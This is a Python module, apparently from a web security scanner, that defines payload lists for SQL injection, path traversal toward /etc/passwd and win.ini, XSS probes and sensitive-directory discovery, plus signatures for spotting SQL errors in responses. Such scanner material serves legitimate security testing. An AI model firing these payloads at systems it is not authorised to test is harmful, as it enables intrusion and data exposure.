"""Built-in payload lists and detection signatures for active testing."""
from __future__ import annotations

WORDLISTS = {
    "sqli_error": ["'", '"', "')", "';", "`", "'--", "' OR '1'='1"],
    "sqli_boolean_true": ["' OR '1'='1", "' OR 1=1-- -", "') OR ('1'='1"],
    "sqli_boolean_false": ["' AND '1'='2", "' AND 1=2-- -", "') AND ('1'='2"],
    "sqli_time": ["' OR SLEEP(5)-- -", "'; WAITFOR DELAY '0:0:5'-- ",
                  "' OR pg_sleep(5)-- -"],
    "traversal": ["../../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd",
                  "....//....//etc/passwd", "/etc/passwd", "..\\..\\..\\windows\\win.ini"],
    "xss": ["<script>confirm(1)</script>", "\"><svg onload=confirm(1)>",
            "'><img src=x onerror=confirm(1)>"],
    "common_dirs": ["admin", "api", "backup", "config", "test", "debug",
                    ".git", ".env", "robots.txt", "swagger.json"],
}

# substrings that strongly indicate a database error surfaced in a response
SQL_ERRORS = [
    "sql syntax", "mysql_fetch", "you have an error in your sql",
    "warning: mysql", "unclosed quotation mark", "quoted string not properly terminated",
    "ora-01756", "ora-00933", "pg::", "psql:", "syntax error at or near",
    "sqlite3.", "sqlite error", "sqlstate", "odbc", "jdbc",
    "microsoft ole db", "native client", "incorrect syntax near",
]
